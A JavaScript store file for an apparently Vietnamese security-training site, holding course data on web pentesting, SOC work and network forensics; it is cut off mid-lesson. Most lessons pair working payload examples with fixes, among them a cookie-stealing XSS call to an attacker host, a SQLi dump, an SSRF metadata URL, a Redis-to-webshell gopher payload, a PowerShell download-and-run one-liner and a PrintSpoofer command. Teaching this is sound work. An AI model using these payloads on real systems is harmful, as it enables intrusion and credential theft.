import { create } from "zustand"
import useNotificationStore from "./useNotificationStore"
import useLabStore from "./useLabStore"
import courseService from "../services/courseService"
import progressService from "../services/progressService"
import certificationService from "../services/certificationService"
import { parseApiError } from "../services/api"

const RAW_INITIAL_COURSES = [
  {
    "id": "mod-web201",
    "code": "WEB-201",
    "category": "web",
    "track": "Red Team / Tác Chiến Tấn Công",
    "title": "Kiểm Thử Xâm Nhập Ứng Dụng Web Nâng Cao & Lỗ Hổng OWASP Top 10",
    "difficulty": "Trung Cấp",
    "difficultyKey": "intermediate",
    "duration": "18 Giờ Học",
    "lessonsCount": 6,
    "labsCount": 4,
    "enrolledCount": "4,120",
    "mitre": "T1190 / T1059",
    "cert": "CEH / eJPT",
    "cvssBase": "9.8 CRITICAL",
    "threatProfile": "Khai Thác Web Độc Hại & Xâm Nhập Ngang Hàng (Lateral Pivot)",
    "description": "Làm chủ các vector tấn công khai thác trên các ứng dụng Single-Page (SPA) và Microservices hiện đại. Đào sâu kỹ thuật bypass filter SQL Injection, DOM & Reflected XSS, SSRF (Server-Side Request Forgery) và BOLA (Broken Object-Level Authorization).",
    "labLink": "/labs",
    "labId": "lab-01",
    "syllabus": [
      {
        "id": "s1",
        "title": "Kiến Trúc Giao Thức HTTP, Thao Túng Headers & Lỗ Hổng CORS",
        "duration": "2h 15m",
        "objective": "Phân tích gói tin raw HTTP/1.1 và HTTP/2, thao túng Origin headers và khai thác cấu hình sai chính sách CORS.",
        "mitre": "T1190 - Khai thác ứng dụng Public-Facing",
        "cve": "CWE-942: Cấu hình CORS quá lỏng lẻo (Overly Permissive CORS)",
        "theory": "Cơ chế Cross-Origin Resource Sharing (CORS) cho phép máy chủ định danh domain nào được phép truy xuất tài nguyên bảo mật. Khi cấu hình sai lầm như phản hồi ngược Origin tùy ý của kẻ tấn công kèm cờ 'Access-Control-Allow-Credentials: true', hacker có thể đọc dữ liệu nhạy cảm của nạn nhân chỉ qua một lượt truy cập trang web độc hại.",
        "codeSnippet": "// Cấu hình CORS lỏng lẻo trong Node.js Express:\napp.use((req, res, next) => {\n  const origin = req.headers.origin;\n  // Regex phản hồi Origin có lỗ hổng: khớp với evil-bank.com.attacker.com\n  if (origin && /bank\\.com/.test(origin)) {\n    res.header('Access-Control-Allow-Origin', origin);\n    res.header('Access-Control-Allow-Credentials', 'true');\n  }\n  next();\n});",
        "codeLanguage": "javascript",
        "payloadExample": "curl -H \"Origin: https://bank.com.attacker.site\" -H \"Cookie: session=eyJhZG1pbiI6dHJ1ZX0\" https://api.bank.com/user/credentials -i",
        "secureSnippet": "// Cấu hình phòng thủ chuẩn Whitelist nghiêm ngặt:\nconst ALLOWED_ORIGINS = new Set([\n  'https://bank.com',\n  'https://app.bank.com'\n]);\n\napp.use((req, res, next) => {\n  const origin = req.headers.origin;\n  if (ALLOWED_ORIGINS.has(origin)) {\n    res.header('Access-Control-Allow-Origin', origin);\n    res.header('Access-Control-Allow-Credentials', 'true');\n    res.header('Vary', 'Origin');\n  }\n  next();\n});",
        "quiz": {
          "question": "Cấu hình CORS nào kết hợp cùng 'Access-Control-Allow-Credentials: true' là nguy hiểm và nghiêm trọng nhất?",
          "options": [
            "Access-Control-Allow-Origin: * (Wildcard kèm credentials)",
            "Access-Control-Allow-Origin tự động phản chiếu Origin tùy ý từ request",
            "Access-Control-Max-Age được thiết lập là 86400",
            "Access-Control-Allow-Methods: GET, POST"
          ],
          "correct": 1,
          "explanation": "Các trình duyệt hiện đại nghiêm cấm ký tự wildcard '*' khi credentials là true, nhưng việc phản hồi ngược Origin tùy ý của kẻ tấn công cho phép bypass hoàn toàn hạn chế này và đánh cắp dữ liệu xác thực."
        }
      },
      {
        "id": "s2",
        "title": "Khai Thác SQL Injection Nâng Cao & Kỹ Thuật Evasion WAF",
        "duration": "3h 45m",
        "objective": "Khai thác SQLi dựa trên Boolean/Time-based, trích xuất schema database tự động và vượt qua WAF ModSecurity.",
        "mitre": "T1190 - Khai thác lỗ hổng cơ sở dữ liệu",
        "cve": "CWE-89: Lỗ hổng chèn mã SQL (SQL Injection)",
        "theory": "SQL Injection xảy ra khi dữ liệu người dùng không tin cậy được ghép trực tiếp vào câu lệnh SQL thay vì dùng tham số hóa (Parameterized Queries). Kỹ sư Red Team sử dụng các kỹ thuật như inline comments, whitespace substitution (URL encoding %09, %0a) và hàm hex/char để vượt qua các bộ lọc Regular Expression của WAF.",
        "codeSnippet": "// Code dễ bị tổn thương với lỗ hổng SQLi:\nconst query = `SELECT id, role, password_hash FROM accounts WHERE department = '${req.query.dept}' AND status = 'ACTIVE'`;\ndb.execute(query);",
        "codeLanguage": "javascript",
        "payloadExample": "IT' UNION SELECT 1, table_name, column_name FROM information_schema.columns WHERE table_schema=database()-- -",
        "secureSnippet": "-- Bản vá an toàn: Sử dụng Prepared Statements (Parameterized Queries)\nPREPARE stmt FROM \n  'SELECT id, role, password_hash FROM accounts \n   WHERE department = ? AND status = ?';\nEXECUTE stmt USING @dept, 'ACTIVE';\nDEALLOCATE PREPARE stmt;",
        "quiz": {
          "question": "Phương pháp phòng ngừa nào mang lại hiệu quả tuyệt đối triệt tiêu 100% rủi ro SQL Injection?",
          "options": [
            "Sử dụng biểu thức chính quy (Regex) loại bỏ ký tự nháy đơn (')",
            "Sử dụng Prepared Statements với Parameterized Queries",
            "Mã hóa Base64 toàn bộ input trước khi đưa vào database",
            "Chỉ cài đặt Web Application Firewall (WAF) ở tầng reverse proxy"
          ],
          "correct": 1,
          "explanation": "Prepared Statements tách biệt hoàn toàn giữa cấu trúc câu lệnh SQL (AST) và dữ liệu đầu vào, khiến dữ liệu người dùng không bao giờ có thể can thiệp làm thay đổi cú pháp truy vấn."
        }
      },
      {
        "id": "s3",
        "title": "DOM-Based & Reflected XSS: Khai Thác Chìm Dưới Trình Duyệt",
        "duration": "3h 00m",
        "objective": "Xác định các Source và Sink nguy hiểm trong Javascript framework, bypass bộ lọc DOMPurify và đánh cắp JWT Token.",
        "mitre": "T1059.007 - Javascript Client Execution",
        "cve": "CWE-79: Cross-Site Scripting (XSS)",
        "theory": "Cross-Site Scripting (XSS) cho phép kẻ tấn công thực thi mã Javascript độc hại trong ngữ cảnh phiên làm việc của nạn nhân. DOM-based XSS xảy ra hoàn toàn ở phía client khi dữ liệu từ các source nguy hiểm (location.search, location.hash, document.referrer) được đưa vào các sink như innerHTML, eval, document.write mà không được khử trùng (sanitization).",
        "codeSnippet": "// Lỗ hổng DOM XSS phía client:\nconst urlParams = new URLSearchParams(window.location.search);\nconst username = urlParams.get('user');\ndocument.getElementById('welcome-message').innerHTML = `Xin chào <b>${username}</b>`;",
        "codeLanguage": "javascript",
        "payloadExample": "\"><img src=x onerror=\"fetch('https://c2.attacker.com/steal?cookie='+encodeURIComponent(document.cookie))\">",
        "secureSnippet": "// Bản vá an toàn: Sử dụng textContent hoặc thư viện DOMPurify\nconst urlParams = new URLSearchParams(window.location.search);\nconst username = urlParams.get('user');\n// Sử dụng textContent đảm bảo dữ liệu luôn được coi là chuỗi văn bản thuần túy\ndocument.getElementById('welcome-message').textContent = username || 'Khách';",
        "quiz": {
          "question": "Thuộc tính nào của Cookie ngăn chặn mã Javascript độc hại đánh cắp session token thông qua document.cookie?",
          "options": [
            "Secure flag",
            "HttpOnly flag",
            "SameSite=Lax",
            "Domain-scoped attribute"
          ],
          "correct": 1,
          "explanation": "Cờ HttpOnly chỉ thị cho trình duyệt rằng cookie này không được phép truy cập thông qua các API client-side như document.cookie, ngăn chặn triệt để hành vi đánh cắp phiên qua XSS."
        }
      },
      {
        "id": "s4",
        "title": "Server-Side Request Forgery (SSRF) & Khai Thác Cloud Metadata",
        "duration": "3h 15m",
        "objective": "Lợi dụng webhook và image fetcher để truy cập mạng nội bộ và chiếm đoạt AWS IMDSv1 token từ 169.254.169.254.",
        "mitre": "T1190 - Khai thác SSRF nhắm vào Cloud Metadata",
        "cve": "CWE-918: Server-Side Request Forgery (SSRF)",
        "theory": "SSRF cho phép kẻ tấn công điều khiển máy chủ backend gửi các request đến các tài nguyên nội bộ mà hacker không thể truy cập trực tiếp từ Internet (như 127.0.0.1, dải IP mạng LAN nội bộ hoặc Cloud Metadata Service 169.254.169.254).",
        "codeSnippet": "// Code backend dễ dính SSRF:\napp.post('/api/fetch-avatar', async (req, res) => {\n  const { imageUrl } = req.body;\n  // Không kiểm tra whitelist IP/domain, tải dữ liệu trực tiếp\n  const response = await axios.get(imageUrl);\n  res.send(response.data);\n});",
        "codeLanguage": "javascript",
        "payloadExample": "http://169.254.169.254/latest/meta-data/iam/security-credentials/production-role",
        "secureSnippet": "// Bản vá phòng thủ SSRF nhiều tầng:\n// 1. Chỉ chấp nhận whitelist domain được phép\n// 2. Chặn các dải IP nội bộ: 127.0.0.0/8, 10.0.0.0/8, 169.254.0.0/16\n// 3. Sử dụng AWS IMDSv2 bắt buộc session token qua HTTP PUT",
        "quiz": {
          "question": "Giải pháp nào của AWS vô hiệu hóa hoàn toàn vector tấn công khai thác SSRF qua Cloud Metadata 169.254.169.254?",
          "options": [
            "Bắt buộc nâng cấp cấu hình lên AWS IMDSv2 với PUT session token",
            "Cấu hình AWS CloudFront cache mọi metadata requests",
            "Đổi địa chỉ link-local từ 169.254 sang 10.0.0.1",
            "Mở rộng Security Group cho phép outbound traffic"
          ],
          "correct": 0,
          "explanation": "IMDSv2 yêu cầu gửi HTTP PUT request để lấy session token trước, sau đó mới dùng token này trong header, chặn đứng hầu hết các cuộc tấn công SSRF đơn giản chỉ hỗ trợ HTTP GET."
        }
      },
      {
        "id": "s5",
        "title": "Lỗ Hổng Logic API, BOLA & Chiếm Quyền Điều Khiển Đối Tượng",
        "duration": "2h 45m",
        "objective": "Dò quét các API endpoint RESTful, kiểm tra authorization matrix và khai thác lỗi IDOR/BOLA để thay đổi hồ sơ quản trị viên.",
        "mitre": "T1078 - Lạm dụng tài khoản hợp lệ",
        "cve": "CWE-639: Thay Đổi Tham Số Ủy Quyền Người Dùng (IDOR / BOLA)",
        "theory": "Broken Object Level Authorization (BOLA/IDOR) đứng vị trí số 1 trong OWASP API Security Top 10. Lỗ hổng xảy ra khi ứng dụng nhận ID đối tượng từ client (ví dụ: /api/orders/1029) nhưng không xác thực xem người dùng gửi request có thực sự sở hữu đối tượng đó hay không.",
        "codeSnippet": "// Endpoint dính BOLA: không kiểm tra quyền sở hữu\napp.get('/api/users/:id/invoices', async (req, res) => {\n  // Lấy id từ URL params thay vì từ authenticated session\n  const invoices = await db.query('SELECT * FROM invoices WHERE user_id = ?', [req.params.id]);\n  res.json(invoices);\n});",
        "codeLanguage": "javascript",
        "payloadExample": "GET /api/users/1/invoices HTTP/1.1\nHost: api.target.com\nAuthorization: Bearer <token_of_user_999>",
        "secureSnippet": "// Bản vá an toàn: Kiểm tra phân quyền dựa trên context xác thực\napp.get('/api/users/:id/invoices', verifyAuth, async (req, res) => {\n  if (req.user.id !== req.params.id && req.user.role !== 'SUPER_ADMIN') {\n    return res.status(403).json({ error: 'Truy cập bị từ chối: Bạn không sở hữu tài nguyên này' });\n  }\n  const invoices = await db.query('SELECT * FROM invoices WHERE user_id = ?', [req.params.id]);\n  res.json(invoices);\n});",
        "quiz": {
          "question": "Tại sao Web Application Firewall (WAF) thường hoàn toàn bất lực trước các lỗ hổng BOLA / IDOR?",
          "options": [
            "BOLA sử dụng phương thức mã hóa SSL 4096-bit",
            "Request có cú pháp hoàn toàn hợp lệ, lỗ hổng nằm ở logic phân quyền tầng nghiệp vụ của ứng dụng",
            "BOLA chỉ xảy ra trên giao thức WebSocket",
            "WAF không thể phân tích các API định dạng JSON"
          ],
          "correct": 1,
          "explanation": "WAF hoạt động dựa trên các mẫu chuỗi độc hại (signatures). Trong BOLA, request chỉ chứa các ID số hoặc UUID hoàn toàn bình thường, do đó chỉ có code nghiệp vụ mới kiểm tra được mối quan hệ sở hữu giữa user và dữ liệu."
        }
      },
      {
        "id": "s6",
        "title": "Thực Chiến Red Team: Chuỗi Tấn Công Khai Thác Tổng Lực (Kill Chain Lab)",
        "duration": "3h 00m",
        "objective": "Kết hợp chuỗi lỗ hổng SSRF + BOLA + Command Injection để chiếm đặc quyền root trên máy chủ mục tiêu và trích xuất Flag.",
        "mitre": "T1190 & T1059 - Chuỗi tấn công tổng lực",
        "cve": "Full Kill Chain: SSRF to Remote Code Execution",
        "theory": "Trong thực tế, các cuộc tấn công mạng nguy hiểm nhất luôn là sự kết hợp của nhiều lỗ hổng nhỏ tạo thành chuỗi tấn công (Exploit Chain). Kỹ sư Red Team liên kết từ một lỗi rò rỉ thông tin đến SSRF, từ SSRF vào dịch vụ Redis nội bộ, và từ Redis ghi SSH authorized_keys để chiếm quyền điều khiển toàn diện hệ thống.",
        "codeSnippet": "// Mô phỏng chuỗi tấn công liên hoàn (Attack Flow):\n// 1. Dò quét API endpoint hở SSRF\n// 2. Pivot vào Redis cache nội bộ qua gopher:// protocol\n// 3. Ghi Webshell vào thư mục /var/www/html/backdoor.php\n// 4. Kích hoạt lệnh trích xuất cờ nhị phân bí mật",
        "codeLanguage": "bash",
        "payloadExample": "gopher://127.0.0.1:6379/_SET%20webdir%20%22%3C%3Fphp%20system(%24_GET%5B'cmd'%5D)%3B%20%3F%3E%22%0ACONFIG%20SET%20dir%20/var/www/html%0ACONFIG%20SET%20dbfilename%20shell.php%0ASAVE",
        "secureSnippet": "// Phòng thủ tổng thể nhiều lớp (Defense in Depth):\n// 1. Phân vùng mạng VLAN / Network Segregation nghiêm ngặt\n// 2. Đặt mật khẩu mạnh (AUTH) và vô hiệu hóa các lệnh nguy hiểm (CONFIG, FLUSHALL) trong Redis\n// 3. Chạy container với cờ Read-Only Root Filesystem",
        "quiz": {
          "question": "Chiến lược phòng thủ kiến trúc nào ngăn chặn hiệu quả nhất việc kẻ tấn công pivot từ một ứng dụng web bị xâm nhập sang các dịch vụ nội bộ khác?",
          "options": [
            "Mô hình Zero Trust và phân đoạn mạng siêu nhỏ (Micro-segmentation)",
            "Tăng thời gian timeout của phiên HTTP lên 24 giờ",
            "Tắt tính năng log của máy chủ web",
            "Chỉ cho phép truy cập website qua giao thức HTTP/1.0"
          ],
          "correct": 0,
          "explanation": "Zero Trust và Micro-segmentation cô lập các ứng dụng trong từng mạng riêng biệt, kiểm soát nghiêm ngặt egress traffic và chỉ cho phép giao tiếp giữa các thành phần được cấp phép rõ ràng."
        }
      }
    ]
  },
  {
    "id": "mod-soc101",
    "code": "SOC-101",
    "category": "defensive",
    "track": "Blue Team / Giám Sát SOC & Phân Tích Mối Đe Dọa",
    "title": "Vận Hành SOC, Săn Lùng Mối Đe Dọa SIEM & Elastic Logstash",
    "difficulty": "Cơ Bản",
    "difficultyKey": "novice",
    "duration": "14 Giờ Học",
    "lessonsCount": 5,
    "labsCount": 3,
    "enrolledCount": "3,890",
    "mitre": "T1078 / T1059",
    "cert": "CompTIA CySA+ / SOC Analyst",
    "cvssBase": "8.5 HIGH",
    "threatProfile": "Phát Hiện Tấn Công APT & Cảnh Báo SIEM (Detection Engineering)",
    "description": "Học cách thiết lập hệ thống giám sát an ninh mạng trung tâm SOC, xây dựng pipeline thu thập log với Elastic Stack, chuẩn hóa chuẩn Sigma rules và điều tra các chiến dịch tấn công APT theo ma trận MITRE ATT&CK.",
    "labLink": "/labs",
    "labId": "lab-02",
    "syllabus": [
      {
        "id": "s1",
        "title": "Kiến Trúc Trung Tâm Giám Sát SOC & Phân Tích Mô Hình Kim Tự Tháp Nỗi Đau (Pyramid of Pain)",
        "duration": "2h 30m",
        "objective": "Nắm vững quy trình xử lý cảnh báo SOC L1/L2/L3 và phân loại Indicators of Compromise (IoC) theo thang đo độ khó của đối thủ.",
        "mitre": "T1078 - Lạm dụng tài khoản hợp lệ",
        "cve": "NIST SP 800-61 Rev 2: Quản Lý Sự Cố An Ninh Mạng",
        "theory": "Kim tự tháp nỗi đau (Pyramid of Pain) của David Bianco chỉ ra mức độ khó khăn mà kẻ tấn công phải đối mặt khi bị phát hiện. Chặn Hash hay IP chỉ gây bất tiện nhỏ, nhưng phát hiện và triệt tiêu TTPs (Chiến thuật, Kỹ thuật và Quy trình) sẽ buộc hacker phải tái cấu trúc toàn bộ chiến dịch tấn công.",
        "codeSnippet": "// Ví dụ cấu hình Logstash Pipeline phân loại mức độ nghiêm trọng:\nfilter {\n  if [event_id] == 4625 {\n    mutate { add_field => { \"alert_severity\" => \"MEDIUM\" } }\n    mutate { add_tag => [ \"failed_logon_attempt\" ] }\n  }\n}",
        "codeLanguage": "ruby",
        "payloadExample": "tail -f /var/log/suricata/eve.json | jq 'select(.alert.severity == 1)'",
        "secureSnippet": "// Cấu hình giám sát SIEM chuẩn:\n// 1. Tự động hóa tương quan sự kiện (Correlation Rules)\n// 2. Tích hợp Threat Intelligence Feed (STIX/TAXII)\n// 3. Kích hoạt phản hồi tự động SOAR khi phát hiện TTP nguy cấp",
        "quiz": {
          "question": "Tầng nào trên đỉnh Kim tự tháp nỗi đau (Pyramid of Pain) gây khó khăn lớn nhất và tốn kém nhất cho kẻ tấn công khi bị chặn?",
          "options": [
            "Địa chỉ IP (IP Addresses)",
            "Mã băm tập tin (Hash Values)",
            "Chiến thuật, Kỹ thuật và Quy trình (TTPs)",
            "Tên miền mạng (Domain Names)"
          ],
          "correct": 2,
          "explanation": "TTPs đại diện cho thói quen và kỹ năng tác chiến cốt lõi của kẻ tấn công. Khi TTP bị vô hiệu hóa, đối thủ phải học lại kỹ năng hoặc đầu tư nghiên cứu các phương thức tấn công hoàn toàn mới."
        }
      },
      {
        "id": "s2",
        "title": "Thu Thập Nhật Ký Sự Kiện Windows Event Logs & Phân Tích Sysmon",
        "duration": "3h 15m",
        "objective": "Cấu hình Microsoft Sysmon để phát hiện tiến trình độc hại, hành vi Process Injection và trích xuất bộ nhớ LSASS.",
        "mitre": "T1059.001 - PowerShell Execution",
        "cve": "Sysmon Event ID 1 & 10: Khởi Tạo Tiến Trình & Truy Cập Bộ Nhớ",
        "theory": "Sysmon cung cấp khả năng giám sát sâu trên Windows. Event ID 1 ghi nhận chi tiết dòng lệnh khởi tạo tiến trình (ParentImage, CommandLine, Hash). Event ID 10 phát hiện các hành vi mở handle vào tiến trình nhạy cảm như lsass.exe để trích xuất mật khẩu qua Mimikatz.",
        "codeSnippet": "<!-- Cấu hình XML Sysmon phát hiện truy cập LSASS trái phép -->\n<Sysmon schemaversion=\"4.90\">\n  <EventFiltering>\n    <ProcessAccess onmatch=\"include\">\n      <TargetImage condition=\"end with\">lsass.exe</TargetImage>\n      <GrantedAccess condition=\"is\">0x1010</GrantedAccess>\n    </ProcessAccess>\n  </EventFiltering>\n</Sysmon>",
        "codeLanguage": "xml",
        "payloadExample": "Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1} -MaxEvents 50",
        "secureSnippet": "<!-- Quy tắc phòng thủ Sysmon: Chặn quyền truy cập không cần thiết vào LSASS -->\n<!-- Bật tính năng RunAsPPL (Protected Process Light) trên Windows Server -->\n<!-- Đăng ký Credential Guard qua Group Policy -->",
        "quiz": {
          "question": "Sysmon Event ID nào ghi lại chi tiết các tiến trình được tạo mới kèm mã băm SHA-256 và command-line đầy đủ?",
          "options": [
            "Event ID 1 (Process Create)",
            "Event ID 3 (Network Connection)",
            "Event ID 7 (Image Loaded)",
            "Event ID 11 (File Create)"
          ],
          "correct": 0,
          "explanation": "Sysmon Event ID 1 là sự kiện cốt lõi của việc phát hiện tiến trình độc hại, ghi nhận ProcessId, Image path, CommandLine, ParentProcessId và Hashes."
        }
      },
      {
        "id": "s3",
        "title": "Xây Dựng Quy Tắc Cảnh Báo Phát Hiện Mối Đe Dọa Với Chuẩn Sigma Rules",
        "duration": "2h 45m",
        "objective": "Viết các quy tắc phát hiện độc lập bằng chuẩn Sigma và biên dịch tự động sang cú pháp truy vấn Elasticsearch DSL và Splunk SPL.",
        "mitre": "T1059.001 - PowerShell Obfuscation",
        "cve": "Sigma Detection Rule: Mã Độc PowerShell Tải Về Payload",
        "theory": "Sigma là tiêu chuẩn định dạng quy tắc phát hiện mối đe dọa mở (Open Detection Format) tương tự như chuẩn Yara cho mã độc hay Suricata cho gói tin mạng. Quy tắc Sigma được viết bằng cú pháp YAML dễ hiểu và có thể chuyển đổi sang mọi nền tảng SIEM thông qua công cụ sigmac.",
        "codeSnippet": "title: Phát Hiện PowerShell Tải File Qua WebClient\nid: b5e43a90-32b0-4f81-a67b-123456789abc\nstatus: production\ndescription: Phát hiện lệnh powershell sử dụng System.Net.WebClient DownloadString\nlogsource:\n    category: process_creation\n    product: windows\ndetection:\n    selection:\n        CommandLine|contains|all:\n            - 'powershell'\n            - 'DownloadString'\n    condition: selection\nlevel: high",
        "codeLanguage": "yaml",
        "payloadExample": "powershell -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://10.10.14.89/agent.ps1'))\"",
        "secureSnippet": "# Phòng thủ chủ động:\n# 1. Bật PowerShell Constrained Language Mode\n# 2. Bật Script Block Logging (Event ID 4104)\n# 3. Kích hoạt tính năng Windows Defender Application Control (WDAC)",
        "quiz": {
          "question": "Lợi ích cốt lõi lớn nhất khi kỹ sư SOC viết quy tắc phát hiện bằng chuẩn Sigma Rule là gì?",
          "options": [
            "Tự động vá lỗi hệ điều hành trong 5 giây",
            "Độc lập với nền tảng SIEM, có thể biên dịch sang Splunk, Elastic, Sentinel hay QRadar",
            "Thay thế hoàn toàn sự cần thiết của tường lửa mạng",
            "Mã hóa toàn bộ ổ cứng người dùng"
          ],
          "correct": 1,
          "explanation": "Sigma mang tính trung lập về nền tảng (Vendor-Agnostic), cho phép chia sẻ tri thức phát hiện giữa các nhóm SOC và chuyển đổi linh hoạt sang bất kỳ SIEM nào."
        }
      },
      {
        "id": "s4",
        "title": "Săn Lùng Mối Đe Dọa Tấn Công Leo Thang Đặc Quyền (Privilege Escalation Hunting)",
        "duration": "3h 00m",
        "objective": "Săn lùng các kỹ thuật khai thác dịch vụ Windows không an toàn (Unquoted Service Paths) và lạm dụng token SeImpersonatePrivilege.",
        "mitre": "T1548 - Lạm dụng cơ chế leo thang đặc quyền",
        "cve": "JuicyPotato / PrintSpoofer Token Impersonation",
        "theory": "Sau khi có quyền truy cập ban đầu dưới dạng tài khoản dịch vụ (như IIS AppPool, SQL Server Service), kẻ tấn công sẽ tìm cách lạm dụng token đặc quyền SeImpersonatePrivilege hoặc SeAssignPrimaryTokenPrivilege để mạo danh tài khoản NT AUTHORITY\\SYSTEM.",
        "codeSnippet": "// Kiểm tra đặc quyền tài khoản trong cmd:\nwhoami /priv\n\n// Cảnh báo SIEM: Phát hiện lệnh PrintSpoofer / JuicyPotato\nSELECT * FROM win_events WHERE command_line LIKE '%PrintSpoofer%' OR command_line LIKE '%-i -c%'",
        "codeLanguage": "sql",
        "payloadExample": "PrintSpoofer.exe -i -c \"powershell -c Start-Process cmd.exe -Verb RunAs\"",
        "secureSnippet": "// Khắc phục & làm sạch quyền:\n// 1. Gỡ bỏ quyền SeImpersonatePrivilege khỏi các service account thông thường\n// 2. Chạy ứng dụng dưới dạng Virtual Accounts hoặc Managed Service Accounts (gMSA)",
        "quiz": {
          "question": "Đặc quyền Windows nào thường bị kẻ tấn công lạm dụng qua công cụ PrintSpoofer để leo thang từ dịch vụ lên SYSTEM?",
          "options": [
            "SeShutdownPrivilege",
            "SeImpersonatePrivilege",
            "SeTimeZonePrivilege",
            "SeUndockPrivilege"
          ],
          "correct": 1,
          "explanation": "SeImpersonatePrivilege cho phép tiến trình mạo danh danh tính bảo mật của bất kỳ client nào kết nối đến Named Pipe được tạo bởi tiến trình đó, tạo điều kiện chiếm quyền SYSTEM."
        }
      },
      {
        "id": "s5",
        "title": "Diễn Tập Quy Trình Ứng Cứu Sự Cố (Incident Response Playbook: Ransomware Containment)",
        "duration": "2h 30m",
        "objective": "Thực hành quy trình cô lập máy trạm nhiễm mã độc, thu hồi khóa giải mã tạm thời và khôi phục hoạt động kinh doanh.",
        "mitre": "T1486 - Mã hóa dữ liệu tống tiền (Data Encrypted for Impact)",
        "cve": "Playbook: Cách ly máy chủ bị mã hóa dữ liệu trong 15 phút",
        "theory": "Khi mã độc tống tiền (Ransomware) bùng phát, tốc độ phản ứng là yếu tố sống còn. Playbook ứng cứu sự cố quy định các bước chuẩn: 1. Phát hiện & Nhận diện chủng loại mã độc; 2. Cô lập mạng máy chủ lập tức; 3. Thu thập bằng chứng RAM; 4. Truy tìm tài khoản khởi phát; 5. Khôi phục từ bản sao lưu độc lập (Immutable Backup).",
        "codeSnippet": "#!/bin/bash\n# Script cô lập máy trạm Linux khẩn cấp qua iptables:\niptables -F\niptables -A INPUT -s 10.10.10.5 -j ACCEPT # Chỉ cho phép IP của máy phân tích IR\niptables -A OUTPUT -d 10.10.10.5 -j ACCEPT\niptables -P INPUT DROP\niptables -P OUTPUT DROP\necho \"[ALERT] Host isolated. Forensic triage in progress.\"",
        "codeLanguage": "bash",
        "payloadExample": "netsh advfirewall set allprofiles state on && netsh advfirewall firewall add rule name=\"Block All Outbound\" dir=out action=block",
        "secureSnippet": "# Khuyến nghị kiến trúc ứng phó:\n# 1. Triển khai EDR với tính năng One-Click Host Isolation\n# 2. Lưu trữ bản sao lưu ngoại tuyến (Air-gapped) hoặc WORM (Write Once, Read Many)\n# 3. Định kỳ tổ chức diễn tập Tabletop Exercise ứng phó khủng hoảng",
        "quiz": {
          "question": "Hành động đầu tiên và khẩn cấp nhất mà chuyên viên IR cần thực hiện khi phát hiện một máy trạm trong mạng LAN đang thực hiện hành vi mã hóa file hàng loạt là gì?",
          "options": [
            "Khởi động lại máy tính nạn nhân ngay lập tức",
            "Gửi email cảnh báo toàn thể nhân viên công ty",
            "Cô lập máy trạm khỏi mạng (Network Isolation) để chặn mã độc lây lan sang các máy khác",
            "Xóa toàn bộ thư mục tạm thời trên ổ đĩa C"
          ],
          "correct": 2,
          "explanation": "Cô lập mạng ngay lập tức cắt đứt liên lạc C2 của mã độc và ngăn chặn hành vi lây lan ngang hàng (Lateral Movement) sang các máy chủ lưu trữ dữ liệu khác trong doanh nghiệp."
        }
      }
    ]
  },
  {
    "id": "mod-net301",
    "code": "NET-301",
    "category": "network",
    "track": "Network Forensics / Điều Tra Gói Tin & Phân Tích Mạng",
    "title": "Điều Tra Gói Tin Mạng, Phân Tích Giao Thức Wireshark & Tấn Công MITM",
    "difficulty": "Trung Cấp",
    "difficultyKey": "intermediate",
    "duration": "16 Giờ Học",
    "lessonsCount": 5,
    "labsCount": 4,
    "enrolledCount": "2,940",
    "mitre": "T1040 / T1557",
    "cert": "Wireshark WCNA / GCFA",
    "cvssBase": "8.2 HIGH",
    "threatProfile": "Nghe Lén Mạng Cục Bộ & Chiếm Đoạt Phiên Truyền Dữ Liệu",
    "description": "Giải mã sâu các gói tin PCAP trong Wireshark và tshark, phát hiện kỹ thuật tấn công đầu độc bộ nhớ ARP Poisoning, giải mã luồng TLS và truy vết kênh truyền dữ liệu ngầm DNS Tunneling.",
    "labLink": "/labs",
    "labId": "lab-03",
    "syllabus": [
      {
        "id": "s1",
        "title": "Kiến Trúc Phân Lớp Mô Hình TCP/IP & Kỹ Thuật Bắt Gói Tin Bằng TShark/Wireshark",
        "duration": "2h 45m",
        "objective": "Làm chủ bộ lọc hiển thị (Display Filters), bộ lọc bắt gói (Capture Filters) và trích xuất dữ liệu tự động với tshark.",
        "mitre": "T1040 - Nghe lén lưu lượng mạng (Network Sniffing)",
        "cve": "Network Forensics: Trích Xuất Payload Từ Gói Tin Raw PCAP",
        "theory": "Phân tích mạng là nền tảng của cả tấn công và phòng thủ. Nắm vững cấu trúc cờ TCP (SYN, ACK, FIN, RST, PSH, URG), cơ chế bắt tay 3 bước và cấu trúc frame Ethernet cho phép điều tra viên phân biệt đâu là lưu lượng hợp lệ và đâu là dấu hiệu của hành vi dò quét độc hại.",
        "codeSnippet": "# Trích xuất các request HTTP GET chứa thông tin đăng nhập bằng tshark:\ntshark -r capture.pcap -Y \"http.request.method == 'POST'\" \\\n  -T fields -e ip.src -e ip.dst -e http.host -e http.file_data",
        "codeLanguage": "bash",
        "payloadExample": "tcpdump -i eth0 -nn -s0 -w incident_dump.pcap \"tcp port 80 or tcp port 443\"",
        "secureSnippet": "# Phòng thủ bảo vệ hạ tầng mạng:\n# 1. Bật tính năng Port Security trên switch Cisco/Juniper\n# 2. Triển khai mã hóa toàn trình IPsec hoặc WireGuard cho mạng nội bộ",
        "quiz": {
          "question": "Bộ lọc Wireshark nào sau đây chỉ hiển thị các kết nối TCP mới bắt đầu (bắt tay 3 bước bước đầu tiên)?",
          "options": [
            "tcp.flags.syn == 1 and tcp.flags.ack == 0",
            "tcp.flags.reset == 1",
            "tcp.port == 80 and tcp.len > 0",
            "ip.version == 4"
          ],
          "correct": 0,
          "explanation": "Gói tin SYN đầu tiên trong quá trình bắt tay TCP có cờ SYN = 1 và ACK = 0, đánh dấu một yêu cầu thiết lập kết nối mới từ client đến server."
        }
      },
      {
        "id": "s2",
        "title": "Điều Tra Luồng TCP/UDP & Nhận Diện Bất Thường Dò Quét Cổng (Port Scanning)",
        "duration": "3h 15m",
        "objective": "Phân biệt các kiểu quét nmap (SYN Scan, FIN Scan, Xmas Scan, Null Scan) qua dấu vết lưu lượng gói tin.",
        "mitre": "T1046 - Dò quét dịch vụ mạng (Network Service Scanning)",
        "cve": "Nmap Stealth Scan Signatures & Snort Rules",
